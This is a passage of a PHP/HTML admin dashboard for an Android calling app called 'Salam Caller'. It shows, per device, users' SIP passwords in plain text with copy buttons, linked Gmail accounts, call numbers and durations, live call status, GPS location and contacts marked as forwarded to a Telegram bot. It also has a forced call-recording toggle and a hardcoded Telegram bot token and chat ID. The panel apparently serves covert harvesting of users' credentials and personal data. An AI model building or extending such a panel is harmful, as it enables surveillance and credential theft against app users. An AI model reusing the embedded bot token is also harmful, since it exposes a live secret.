        $totalContactsCounted = (int)$pdo->query('SELECT COALESCE(SUM(contacts_count), 0) FROM devices')->fetchColumn();

        $tgReportSerial = (int)get_setting($pdo, 'tg_report_serial', '0');
        $tgCountTotal = (int)get_setting($pdo, 'tg_count_total', '0');
        $tgCountDevice = (int)get_setting($pdo, 'tg_count_device', '0');
        $tgCountSipLogin = (int)get_setting($pdo, 'tg_count_sip_login', '0');
        $tgCountContacts = (int)get_setting($pdo, 'tg_count_contacts', '0');
        $tgCountCalls = (int)get_setting($pdo, 'tg_count_calls', '0');
        $tgCountTransfer = (int)get_setting($pdo, 'tg_count_transfer', '0');
        $tgCountRecharge = (int)get_setting($pdo, 'tg_count_recharge', '0');
        $tgCountChat = (int)get_setting($pdo, 'tg_count_chat', '0');

        $maintEnabled = get_setting($pdo, 'maintenance_enabled', '0') === '1';
        $maintBlocking = get_setting($pdo, 'maintenance_blocking', '0') === '1';
        $maintTitle = get_setting($pdo, 'maintenance_title', 'App Maintenance');
        $maintMsg = get_setting($pdo, 'maintenance_message', '');
        $maintEta = get_setting($pdo, 'maintenance_eta', '');
        $maintUntilTs = max(0, (int)get_setting($pdo, 'maintenance_until_ts', '0'));
        $maintUntilInput = $maintUntilTs > 0 ? date('Y-m-d\TH:i', $maintUntilTs) : '';

        $updEnabled = get_setting($pdo, 'update_enabled', '0') === '1';
        $updForce = get_setting($pdo, 'update_force', '0') === '1';
        $updCode = get_setting($pdo, 'update_version_code', '3');
        $updName = get_setting($pdo, 'update_version_name', '3.0');
        $updTitle = get_setting($pdo, 'update_title', 'New Update Available');
        $updMsg = get_setting($pdo, 'update_message', '');
        $updUrl = get_setting($pdo, 'update_download_url', '');
        $updUntilTs = max(0, (int)get_setting($pdo, 'update_until_ts', '0'));
        $updUntilInput = $updUntilTs > 0 ? date('Y-m-d\TH:i', $updUntilTs) : '';

        $featSip = get_setting($pdo, 'feature_sip_enabled', '1') === '1';
        $featSim = get_setting($pdo, 'feature_sim_enabled', '1') === '1';
        $featMsg = get_setting($pdo, 'feature_messaging_enabled', '1') === '1';
        $featForceRec = get_setting($pdo, 'feature_force_record', '0') === '1';

        $devAboutEnabled = get_setting($pdo, 'dev_about_enabled', '1') === '1';
        $devMobileCall = get_setting($pdo, 'dev_mobile_call', '1') === '1';
        $devIpCall1 = get_setting($pdo, 'dev_ip_call_1', '1') === '1';
        $devIpCall2 = get_setting($pdo, 'dev_ip_call_2', '1') === '1';
        $devMail = get_setting($pdo, 'dev_mail', '1') === '1';
        $devGmail = get_setting($pdo, 'dev_gmail', '1') === '1';
        $devFacebook = get_setting($pdo, 'dev_facebook', '1') === '1';
        $devMessenger = get_setting($pdo, 'dev_messenger', '1') === '1';
        $devTgChannel = get_setting($pdo, 'dev_tg_channel', '1') === '1';
        $devTgId = get_setting($pdo, 'dev_tg_id', '1') === '1';

        $featureControls = get_feature_controls($pdo);
        $dynamicItemsList = get_dynamic_items($pdo);
        $balanceApiTemplate = get_setting($pdo, 'balance_api_template', 'https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}');
        $sipRechargeUrlTemplate = get_setting($pdo, 'sip_recharge_url_template', 'https://{domain}/#recharge');

        // Query devices BEFORE building chat threads so model/SIP/serial always hydrate!
        $devices = $pdo->query('SELECT * FROM devices ORDER BY device_serial ASC')->fetchAll();

        $devicesInspectorData = build_devices_inspector_map($pdo, $devices, $cutoff);

        // Live Chat threads grouped strictly per isolated device_id
        $chatStatsRows = $pdo->query("
            SELECT
                device_id,
                COUNT(*) AS msg_count,
                SUM(CASE WHEN sender_role = 'user' AND is_read_by_admin = 0 THEN 1 ELSE 0 END) AS unread_count,
                MAX(id) AS last_id
            FROM live_chat_messages
            GROUP BY device_id
        ")->fetchAll();
        $chatStatsByDev = [];
        $totalUnreadChat = 0;
        $lastMsgIds = [];
        foreach ($chatStatsRows as $cs) {
            $did = (string)$cs['device_id'];
            $uCnt = (int)($cs['unread_count'] ?? 0);
            $totalUnreadChat += $uCnt;
            $lId = (int)($cs['last_id'] ?? 0);
            if ($lId > 0) $lastMsgIds[] = $lId;
            $chatStatsByDev[$did] = [
                'msg_count' => (int)($cs['msg_count'] ?? 0),
                'unread_count' => $uCnt,
                'last_id' => $lId,
                'last_text' => '',
                'last_at' => 0,
            ];
        }
        if (!empty($lastMsgIds)) {
            $inPlaceholders = implode(',', array_fill(0, count($lastMsgIds), '?'));
            $lmStmt = $pdo->prepare("SELECT id, device_id, sender_role, message_text, file_name, created_at FROM live_chat_messages WHERE id IN ({$inPlaceholders})");
            $lmStmt->execute($lastMsgIds);
            foreach ($lmStmt->fetchAll() as $lm) {
                $did = (string)$lm['device_id'];
                if (isset($chatStatsByDev[$did])) {
                    $preview = trim((string)$lm['message_text']);
                    if ($preview === '' && trim((string)$lm['file_name']) !== '') {
                        $preview = '📎 ' . trim((string)$lm['file_name']);
                    }
                    $chatStatsByDev[$did]['last_text'] = $preview;
                    $chatStatsByDev[$did]['last_at'] = (int)$lm['created_at'];
                }
            }
        }

        $devicesById = [];
        foreach ($devices as $dRow) {
            $devicesById[(string)$dRow['device_id']] = $dRow;
        }
        $chatUserThreads = [];
        foreach ($devices as $dRow) {
            $did = (string)$dRow['device_id'];
            $st = $chatStatsByDev[$did] ?? ['msg_count' => 0, 'unread_count' => 0, 'last_text' => '', 'last_at' => 0];
            $chatUserThreads[] = [
                'device_id' => $did,
                'device_serial' => (int)$dRow['device_serial'],
                'device_model' => (string)($dRow['device_model'] ?: 'Android Device'),
                'sip_username' => (string)($dRow['sip_username'] ?: ''),
                'is_online' => ((int)$dRow['is_online'] === 1 && (int)$dRow['last_seen_at'] >= $cutoff),
                'msg_count' => (int)$st['msg_count'],
                'unread_count' => (int)$st['unread_count'],
                'last_text' => (string)$st['last_text'],
                'last_at' => (int)$st['last_at'],
            ];
        }
        foreach ($chatStatsByDev as $did => $st) {
            if (!isset($devicesById[$did])) {
                $chatUserThreads[] = [
                    'device_id' => $did,
                    'device_serial' => 0,
                    'device_model' => 'User Device',
                    'sip_username' => '',
                    'is_online' => false,
                    'msg_count' => (int)$st['msg_count'],
                    'unread_count' => (int)$st['unread_count'],
                    'last_text' => (string)$st['last_text'],
                    'last_at' => (int)$st['last_at'],
                ];
            }
        }
        usort($chatUserThreads, function (array $a, array $b): int {
            if ($a['unread_count'] !== $b['unread_count']) {
                return $b['unread_count'] <=> $a['unread_count'];
            }
            if ($a['last_at'] !== $b['last_at']) {
                return $b['last_at'] <=> $a['last_at'];
            }
            return $a['device_serial'] <=> $b['device_serial'];
        });

        $activeChatDevice = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_GET['chat_device'] ?? '')));
        if ($activeChatDevice === '' && !empty($chatUserThreads)) {
            $activeChatDevice = (string)$chatUserThreads[0]['device_id'];
        }
        $activeChatMeta = null;
        foreach ($chatUserThreads as $th) {
            if ($th['device_id'] === $activeChatDevice) {
                $activeChatMeta = $th;
                break;
            }
        }
        $activeChatMessages = [];
        if ($activeChatDevice !== '') {
            if (isset($_GET['chat_device'])) {
                $pdo->prepare("UPDATE live_chat_messages SET is_read_by_admin = 1 WHERE device_id = ? AND sender_role = 'user' AND is_read_by_admin = 0")
                    ->execute([$activeChatDevice]);
                if ($activeChatMeta !== null && $activeChatMeta['unread_count'] > 0) {
                    $totalUnreadChat = max(0, $totalUnreadChat - $activeChatMeta['unread_count']);
                }
            }
            $cStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id ASC LIMIT 200');
            $cStmt->execute([$activeChatDevice]);
            foreach ($cStmt->fetchAll() as $cmRow) {
                $activeChatMessages[] = format_chat_row($cmRow, true);
            }
        }

        $tgBotToken = get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE');
        $tgChatId = get_setting($pdo, 'tg_chat_id', '5916486983');
        $tgRelayConfigured = ($tgBotToken !== '' && $tgChatId !== '');

        $activeNotif = $pdo->query('SELECT * FROM notifications WHERE is_active = 1 ORDER BY id DESC LIMIT 1')->fetch();
        $notifHistoryRows = $pdo->query('SELECT * FROM notifications ORDER BY id DESC LIMIT 20')->fetchAll();
        $featureCatalog = feature_control_catalog();
    ?>

        <!-- Unified Icon-Tile Control Dock (All inside ONE UI) -->
        <div class="hub-grid" role="tablist" aria-label="Control center modules">
            <button type="button" class="hub-tile active" data-module="all" onclick="selectModule('all', this)">
                <span class="icon-badge" style="--c: var(--blue);"><?= icon_svg('grid', 20) ?></span>
                <span>All Dashboard</span>
            </button>
            <button type="button" class="hub-tile" data-module="livechat" onclick="selectModule('livechat', this)">
                <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('message', 20) ?></span>
                <span id="hubLiveChatLabel">Live Chat <?= $totalUnreadChat > 0 ? '(' . $totalUnreadChat . ' new)' : '' ?></span>
            </button>
            <button type="button" class="hub-tile" data-module="devices" onclick="selectModule('devices', this)">
                <span class="icon-badge" style="--c: var(--emerald);"><?= icon_svg('devices', 20) ?></span>
                <span id="hubDevicesLabel">Devices (<?= $totalDevices ?>)</span>
            </button>
            <button type="button" class="hub-tile" data-module="controls" onclick="selectModule('controls', this)">
                <span class="icon-badge" style="--c: var(--amber);"><?= icon_svg('wrench', 20) ?></span>
                <span>Maintenance &amp; Update</span>
            </button>
            <button type="button" class="hub-tile" data-module="features" onclick="selectModule('features', this)">
                <span class="icon-badge" style="--c: var(--indigo);"><?= icon_svg('sliders', 20) ?></span>
                <span>All Controls (<?= count($featureControls) ?>+)</span>
            </button>
            <button type="button" class="hub-tile" data-module="reports" onclick="selectModule('reports', this)">
                <span class="icon-badge" style="--c: var(--cyan);"><?= icon_svg('activity', 20) ?></span>
                <span id="hubReportsLabel">Bot Reports (<?= $tgCountTotal ?>)</span>
            </button>
            <button type="button" class="hub-tile" data-module="relay" onclick="selectModule('relay', this)">
                <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('send', 20) ?></span>
                <span>Telegram &amp; Lock</span>
            </button>
            <button type="button" class="hub-tile" data-module="developer" onclick="selectModule('developer', this)">
                <span class="icon-badge" style="--c: var(--cobalt);"><?= icon_svg('user', 20) ?></span>
                <span>Developer About</span>
            </button>
        </div>

        <!-- KPI Stats Grid (Zero Heavy Storage — Counts Only) -->
        <section class="module-sec" data-sec="overview">
            <div class="kpi-grid">
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('devices', 16) ?></span>
                        <span class="pill pill-blue">Installed</span>
                    </div>
                    <div class="kpi-num" id="kpiTotalDevices" style="color:var(--blue);"><?= $totalDevices ?></div>
                    <div class="kpi-lbl">Total Devices</div>
                    <div class="kpi-sub">Unique Android installs</div>
                </div>

                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wifi', 16) ?></span>
                        <span class="pill pill-green" id="kpiOnlineBadge"><?= $onlineDevices ?> Live</span>
                    </div>
                    <div class="kpi-num">
                        <span id="kpiOnlineNum" style="color:var(--emerald);"><?= $onlineDevices ?></span>
                        <span id="kpiOfflineNum" style="font-size:17px; color:var(--muted);">/ <?= $offlineDevices ?></span>
                    </div>
                    <div class="kpi-lbl">Online / Offline</div>
                    <div class="kpi-sub">Active within 90 seconds</div>
                </div>

                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 16) ?></span>
                        <span class="pill <?= $liveActiveCalls > 0 ? 'pill-red' : 'pill-gray' ?>" id="kpiCallsBadge">
                            <?php if ($liveActiveCalls > 0): ?><span class="dot dot-red"></span><?php endif; ?>
                            <?= $liveActiveCalls ?> Live
                        </span>
                    </div>
                    <div class="kpi-num" id="kpiLiveCallsNum" style="color:<?= $liveActiveCalls > 0 ? 'var(--crimson)' : 'var(--text)' ?>;"><?= $liveActiveCalls ?></div>
                    <div class="kpi-lbl">Total Active Calls</div>
                    <div class="kpi-sub">Connected total: <?= $totalConnectedSum ?></div>
                </div>

                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('phone-off', 16) ?></span>
                        <span class="pill pill-amber">Failed / Missed</span>
                    </div>
                    <div class="kpi-num" style="color:var(--amber);"><?= $totalFailedSum ?></div>
                    <div class="kpi-lbl">Total Failed Calls</div>
                    <div class="kpi-sub">Unanswered &amp; dropped calls</div>
                </div>

                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                        <span class="pill pill-indigo">Telegram Instant</span>
                    </div>
                    <div class="kpi-num" id="kpiTgTotalNum" style="color:var(--indigo);"><?= $tgCountTotal ?></div>
                    <div class="kpi-lbl">Instant Bot Reports</div>
                    <div class="kpi-sub" id="kpiTgSerialSub">Last serial #<?= sprintf('%05d', $tgReportSerial) ?> • 0 KB cPanel logs</div>
                </div>
            </div>
        </section>

        <!-- Devices Monitor Grid View (All 14 Requested Fields with Icons) -->
        <section id="devices" class="module-sec" data-sec="devices">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('devices', 16) ?></span>
                    <span>Live Devices Monitor Grid</span>
                    <span class="pill pill-green"><?= $onlineDevices ?> Online</span>
                </h2>
                <div style="display:flex; flex-wrap:wrap; gap:8px; align-items:center;">
                    <div class="seg-group">
                        <button type="button" class="seg-btn active" onclick="filterDevices('all', this)">All</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('online', this)">Online</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('incall', this)">In Call</button>
                        <button type="button" class="seg-btn" onclick="filterDevices('offline', this)">Offline</button>
                    </div>
                    <div class="seg-group">
                        <button type="button" id="devViewGridBtn" class="seg-btn active" onclick="setSectionView('devices', 'grid')"><?= icon_svg('grid', 13) ?> Grid</button>
                        <button type="button" id="devViewTableBtn" class="seg-btn" onclick="setSectionView('devices', 'table')"><?= icon_svg('list', 13) ?> Table</button>
                    </div>
                </div>
            </div>

            <?php if (empty($devices)): ?>
                <div class="card" style="text-align:center; padding:32px; color:var(--muted);">
                    No devices registered yet. Devices appear automatically after opening Salam Caller.
                </div>
            <?php else: ?>
                <div id="devicesGridView" class="devices-grid">
                    <?php foreach ($devices as $d):
                        $devId = (string)$d['device_id'];
                        $online = ((int)$d['is_online'] === 1) && ((int)$d['last_seen_at'] >= $cutoff);
                        $inCall = $online && ((int)$d['active_call'] === 1);
                        $isBlocked = ((int)($d['is_blocked'] ?? 0) === 1);
                        $statusKey = $inCall ? 'online incall' : ($online ? 'online' : 'offline');
                        $contactTotal = (int)($d['contacts_count'] ?? 0);
                        $lastCallLabel = trim((string)($d['last_call_number'] ?? ''));
                        $lastDir = trim((string)($d['last_call_direction'] ?? ''));
                        $lastDur = trim((string)($d['last_call_duration'] ?? ''));
                        $lastTime = trim((string)($d['last_call_time'] ?? ''));
                    ?>
                        <div class="card device-card" data-device-status="<?= $statusKey ?>" style="display:flex; flex-direction:column; gap:12px;">
                            <div class="card-head" style="margin-bottom:0;">
                                <div class="card-title-wrap">
                                    <span class="icon-badge" style="--c: <?= $inCall ? 'var(--crimson)' : ($online ? 'var(--emerald)' : '#64748b') ?>;">
                                        <?= icon_svg('devices', 20) ?>
                                    </span>
                                    <div>
                                        <h2>#<?= (int)$d['device_serial'] ?> • <?= h((string)$d['device_model'] ?: 'Android Device') ?></h2>
                                        <small>Apps Version: v<?= h((string)$d['app_version'] ?: '1.0') ?> • Android <?= h((string)$d['android_version'] ?: '?') ?></small>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                    <span class="pill <?= $online ? 'pill-green' : 'pill-gray' ?>">
                                        <span class="dot <?= $online ? 'dot-green' : 'dot-gray' ?>"></span>
                                        <?= $online ? 'Online' : 'Offline' ?>
                                    </span>
                                    <?php if ($inCall): ?>
                                        <span class="pill pill-red"><span class="dot dot-red"></span> Active Call</span>
                                    <?php endif; ?>
                                    <?php if ($isBlocked): ?>
                                        <span class="pill pill-amber">Paused</span>
                                    <?php endif; ?>
                                </div>
                            </div>

                            <div class="info-tile-grid">
                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('shield', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Device ID</div>
                                        <div class="info-val mono" title="<?= h($devId) ?>"><?= h($devId) ?></div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyText(<?= h((string)json_encode($devId)) ?>, this)">Copy</button>
                                </div>

                                <?php $cardSipPass = (string)($devicesInspectorData[$devId]['sip_password'] ?? ($d['sip_password'] ?? '')); ?>
                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP profile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Active SIP Handle</div>
                                        <div class="info-val mono" data-dev-sip="<?= h($devId) ?>" title="<?= h((string)$d['sip_username']) ?>">
                                            <?= h((string)($d['sip_username'] ?: 'Not configured')) ?>
                                        </div>
                                    </div>
                                    <?php if (!empty($d['sip_username'])): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode((string)$d['sip_username'])) ?>, 'SIP Handle', this)" title="Copy SIP Handle"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP password">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('lock', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Login Password</div>
                                        <div class="info-val mono" data-dev-pass="<?= h($devId) ?>" title="<?= h($cardSipPass) ?>">
                                            <?= h($cardSipPass !== '' ? $cardSipPass : 'Not saved') ?>
                                        </div>
                                    </div>
                                    <?php if ($cardSipPass !== ''): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode($cardSipPass)) ?>, 'SIP Password', this)" title="Copy SIP Password"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to inspect balance">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wallet', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Balance</div>
                                        <div class="info-val" data-dev-bal="<?= h($devId) ?>"><?= h((string)($d['sip_balance'] ?: '—')) ?></div>
                                    </div>
                                    <?php if (!empty($d['sip_balance']) && $d['sip_balance'] !== '—'): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="event.stopPropagation(); copyValueWithToast(<?= h((string)json_encode((string)$d['sip_balance'])) ?>, 'SIP Balance', this)" title="Copy Balance"><?= icon_svg('copy', 13) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Total Active Call</div>
                                        <div class="info-val">
                                            <?= $inCall ? '1 Live' : '0 Live' ?> • <?= (int)($d['total_connected_calls'] ?? 0) ?> Total
                                        </div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('phone-off', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Total Failed Call</div>
                                        <div class="info-val"><?= (int)($d['total_failed_calls'] ?? 0) ?> Failed</div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--gmail);"><?= icon_svg('mail', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Gmail</div>
                                        <div class="info-val" title="<?= h((string)($d['gmail'] ?? '')) ?>"><?= h((string)($d['gmail'] ?: 'Not linked')) ?></div>
                                    </div>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('contacts', 15) ?></span>
                                    <div style="min-width:0;">
                                        <div class="info-lbl">Contacts (.txt JSON)</div>
                                        <div class="info-val"><?= $contactTotal ?> Contacts → Bot</div>
                                    </div>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wifi', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Network (WiFi Speed Hz / Mobile SIM 4G/5G)</div>
                                        <div class="info-val" title="<?= h((string)($d['network_info'] ?? '')) ?>">
                                            <?= h((string)($d['network_info'] ?: 'Unknown Network')) ?>
                                        </div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode((string)($d['network_info'] ?: 'Unknown Network'))) ?>, 'Network Info', this)" title="Copy Network Info"><?= icon_svg('copy', 13) ?></button>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cobalt);"><?= icon_svg('clock', 15) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Last Activity &amp; Location</div>
                                        <?php if ($inCall): ?>
                                            <div class="info-val" style="color:var(--crimson);">
                                                LIVE <?= h((string)($d['active_call_channel'] ?: 'Call')) ?>: <?= h((string)($d['active_call_number'] ?: 'In Call')) ?>
                                            </div>
                                        <?php elseif ($lastCallLabel !== ''): ?>
                                            <div class="info-val" title="<?= h("{$lastDir} {$lastCallLabel} • {$lastDur} • {$lastTime}") ?>">
                                                <?= h($lastDir ?: 'Call') ?>: <?= h($lastCallLabel) ?> • <?= h($lastDur ?: '00:00') ?> • <?= h($lastTime) ?>
                                            </div>
                                        <?php else: ?>
                                            <div class="info-val" style="color:var(--muted);">Seen <?= date('d M, h:i A', (int)$d['last_seen_at']) ?> • <?= h((string)($d['location_text'] ?: 'No GPS')) ?></div>
                                        <?php endif; ?>
                                    </div>
                                </div>
                            </div>

                            <div style="display:flex; flex-wrap:wrap; gap:8px; margin-top:auto;">
                                <button type="button" class="btn btn-primary btn-sm" style="flex:1 1 100%; justify-content:center;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)">
                                    <?= icon_svg('eye', 14) ?> View &amp; Copy SIP Details
                                </button>
                                <button type="button" class="btn btn-soft btn-sm" style="flex:1;" onclick="openLiveChatWithDevice(<?= h((string)json_encode($devId)) ?>)">
                                    <?= icon_svg('message', 14) ?> Private Chat
                                </button>
                                <form method="post" style="margin:0;">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="toggle_device_block">
                                    <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                    <input type="hidden" name="block_state" value="<?= $isBlocked ? '0' : '1' ?>">
                                    <button type="submit" class="btn btn-sm <?= $isBlocked ? 'btn-green' : 'btn-amber' ?>">
                                        <?= icon_svg('lock', 13) ?> <?= $isBlocked ? 'Unblock' : 'Pause' ?>
                                    </button>
                                </form>
                                <form method="post" style="margin:0;" onsubmit="return confirm('Delete this device permanently?');">
                                    <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                    <input type="hidden" name="act" value="delete_device">
                                    <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                    <button type="submit" class="btn btn-red btn-sm">
                                        <?= icon_svg('trash', 13) ?> Delete
                                    </button>
                                </form>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>

                <!-- Optional Devices Table View -->
                <div id="devicesTableView" class="card hidden">
                    <div class="table-wrap">
                        <table>
                            <thead>
                                <tr>
                                    <th>Serial</th>
                                    <th>Device Name</th>
                                    <th>Device ID</th>
                                    <th>SIP Handle</th>
                                    <th>SIP Password</th>
                                    <th>SIP Balance</th>
                                    <th>Active / Failed</th>
                                    <th>Network</th>
                                    <th>Status</th>
                                    <th>Apps Ver</th>
                                    <th>Contacts</th>
                                    <th>Actions</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($devices as $d):
                                    $devId = (string)$d['device_id'];
                                    $tblSipPass = (string)($devicesInspectorData[$devId]['sip_password'] ?? ($d['sip_password'] ?? ''));
                                    $online = ((int)$d['is_online'] === 1) && ((int)$d['last_seen_at'] >= $cutoff);
                                    $inCall = $online && ((int)$d['active_call'] === 1);
                                    $contactTotal = (int)($d['contacts_count'] ?? 0);
                                ?>
                                    <tr>
                                        <td><strong>#<?= (int)$d['device_serial'] ?></strong></td>
                                        <td><?= h((string)($d['device_model'] ?: 'Android')) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode($devId)) ?>, 'Device ID', this)" title="Click to copy Device ID"><?= h($devId) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view &amp; copy SIP profile"><?= h((string)($d['sip_username'] ?: '—')) ?></td>
                                        <td class="mono" style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode($tblSipPass)) ?>, 'SIP Password', this)" title="Click to copy SIP Password"><?= h($tblSipPass !== '' ? $tblSipPass : '—') ?></td>
                                        <td style="cursor:pointer;" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)" title="Click to view balance"><?= h((string)($d['sip_balance'] ?: '—')) ?></td>
                                        <td><?= $inCall ? 'LIVE' : (int)($d['total_connected_calls'] ?? 0) ?> / <?= (int)($d['total_failed_calls'] ?? 0) ?></td>
                                        <td style="cursor:pointer;" onclick="copyValueWithToast(<?= h((string)json_encode((string)($d['network_info'] ?: '—'))) ?>, 'Network Info', this)" title="Click to copy Network Info"><?= h((string)($d['network_info'] ?: '—')) ?></td>
                                        <td><span class="pill <?= $online ? 'pill-green' : 'pill-gray' ?>"><?= $online ? 'Online' : 'Offline' ?></span></td>
                                        <td>v<?= h((string)($d['app_version'] ?: '3.0')) ?></td>
                                        <td><?= $contactTotal ?> → Bot</td>
                                        <td>
                                            <button type="button" class="btn btn-primary btn-sm" onclick="openDeviceInspector(<?= h((string)json_encode($devId)) ?>)"><?= icon_svg('eye', 13) ?> View</button>
                                            <button type="button" class="btn btn-soft btn-sm" onclick="openLiveChatWithDevice(<?= h((string)json_encode($devId)) ?>)"><?= icon_svg('message', 13) ?> Chat</button>
                                            <form method="post" style="margin:0; display:inline;" onsubmit="return confirm('Delete this device permanently?');">
                                                <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                                <input type="hidden" name="act" value="delete_device">
                                                <input type="hidden" name="target_device_id" value="<?= h($devId) ?>">
                                                <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Delete</button>
                                            </form>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                </div>
            <?php endif; ?>
        </section>

        <!-- Maintenance, Update & Push Notification Grid (With Live Countdown Timers) -->
        <section id="controls" class="module-sec" data-sec="controls">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 16) ?></span>
                    <span>Maintenance, App Update &amp; Push Notifications</span>
                </h2>
            </div>

            <div class="grid-3">
                <!-- Maintenance Control Card -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--amber);"><?= icon_svg('wrench', 20) ?></span>
                            <div>
                                <h2>Maintenance Control</h2>
                                <small>Push live banner or lock screen + timer</small>
                            </div>
                        </div>
                        <span class="pill <?= $maintEnabled ? 'pill-amber' : 'pill-gray' ?>"><?= $maintEnabled ? 'LIVE ON' : 'OFF' ?></span>
                    </div>

                    <?php if ($maintUntilTs > 0): ?>
                        <div class="mini-countdown" data-countdown-ts="<?= $maintUntilTs ?>">
                            <div style="font-size:11px; font-weight:800; color:var(--amber);">ACTIVE MAINTENANCE COUNTDOWN</div>
                            <div class="mini-cd-grid">
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-d">00</div><div class="mini-cd-lbl">DAYS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-h">00</div><div class="mini-cd-lbl">HRS</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-m">00</div><div class="mini-cd-lbl">MIN</div></div>
                                <div class="mini-cd-cell"><div class="mini-cd-val cd-s">00</div><div class="mini-cd-lbl">SEC</div></div>
                            </div>
                        </div>
                    <?php endif; ?>

                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_maintenance">
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 15) ?></span>
                                <span>Turn Maintenance ON</span>
                            </span>
                            <input type="checkbox" name="maintenance_enabled" value="1" <?= $maintEnabled ? 'checked' : '' ?>>
                        </label>
                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
